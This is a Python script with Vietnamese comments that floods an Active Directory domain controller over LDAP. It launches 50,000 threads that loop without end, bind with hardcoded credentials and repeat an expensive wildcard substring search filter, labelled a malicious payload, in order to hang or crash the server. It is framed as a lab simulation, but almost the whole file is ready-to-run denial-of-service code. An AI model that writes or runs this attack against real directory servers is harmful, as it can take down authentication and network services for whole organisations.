import ldap3
import time
from concurrent.futures import ThreadPoolExecutor

TARGET_HOST = '192.168.100.10' # IP máy chủ DC trong Lab của bạn
LDAP_PORT = 389
BASE_DN = 'DC=levanduy074,DC=it' # Base DN của Domain Controller

LDAP_USER = 'LVD1@levanduy074.it'
LDAP_PASS = '1'
# -------------------------------------------------------------

NUM_THREADS = 50000  # Tăng số luồng để gây tải nặng hơn
# Dùng "None" để chạy vòng lặp vĩnh viễn (Nhấn Ctrl+C để dừng)
LOOP_COUNT_PER_THREAD = None 

# Payload "tốn kém" đã tạo
PAYLOAD_STRING = "*a*b*c*d*e*f*g*h*i*j*k*l*m*n*o*p*q*r*s*t*u*v*w*x*y*z*"
MALICIOUS_FILTER = f"(&(objectClass=user)(| (description={PAYLOAD_STRING}) (displayName={PAYLOAD_STRING}) (mail={PAYLOAD_STRING}) ))"
# =============================================================

def send_complex_query(thread_id, target_host, target_port, base_dn, search_filter, loop_count):
    print(f"[Thread {thread_id}] Khởi động.")
    
    run_forever = loop_count is None
    i = 0

    while run_forever or i < loop_count:
        try:
            # Thiết lập kết nối
            server = ldap3.Server(target_host, port=target_port, get_info=ldap3.NONE, connect_timeout=5)
            
            conn = ldap3.Connection(server, user=LDAP_USER, password=LDAP_PASS,  auto_bind=True)

            # Gửi truy vấn tìm kiếm phức tạp
            conn.search(search_base=base_dn, search_filter=search_filter, search_scope=ldap3.SUBTREE, attributes=['*'])

            conn.unbind()
            if not run_forever:
                i += 1

        except ldap3.core.exceptions.LDAPSocketOpenError as e:
            # Thường xảy ra khi máy chủ bị sập hoặc quá tải
            print(f"[Thread {thread_id}] Lần {i+1}: Không thể kết nối. Máy chủ có thể đã sập/treo. Lỗi: {e}")
            time.sleep(1)
        except ldap3.core.exceptions.LDAPInvalidCredentialsResult as e:
            print(f"[Thread {thread_id}] Lỗi XÁC THỰC. Kiểm tra lại LDAP_USER và LDAP_PASS. Lỗi: {e}")
            break # Dừng luồng này nếu sai mật khẩu
        except Exception as e:
            # Các lỗi khác (ví dụ: truy vấn bị chặn)
            # print(f"[Thread {thread_id}] Lần {i+1}: Lỗi xảy ra: {e}")
            time.sleep(0.1)
            if not run_forever:
                i += 1
            
    print(f"[Thread {thread_id}] Hoàn tất.")

def main():
    loop_str = "nhấn Ctrl+C để dừng" if LOOP_COUNT_PER_THREAD is None else f"{LOOP_COUNT_PER_THREAD} lần"
    print(f"Bắt đầu mô phỏng tấn công DoS lên {TARGET_HOST}:{LDAP_PORT}")
    print(f"Sử dụng {NUM_THREADS} luồng, mỗi luồng gửi {loop_str}.")
    print(f"Payload: {MALICIOUS_FILTER}")
    
    start_time = time.time()
    
    with ThreadPoolExecutor(max_workers=NUM_THREADS) as executor:
        try:
            futures = [executor.submit(send_complex_query, i + 1, TARGET_HOST, LDAP_PORT, BASE_DN, MALICIOUS_FILTER, LOOP_COUNT_PER_THREAD) 
                       for i in range(NUM_THREADS)]
            
            for future in futures:
                future.result()
        except KeyboardInterrupt:
            print("\n[MAIN] Đã nhận lệnh (Ctrl+C). Đang yêu cầu các luồng dừng...")
            executor.shutdown(wait=False, cancel_futures=True)

    end_time = time.time()
    print(f"Tổng thời gian chạy: {end_time - start_time:.2f} giây.")

if __name__ == "__main__":
    main()
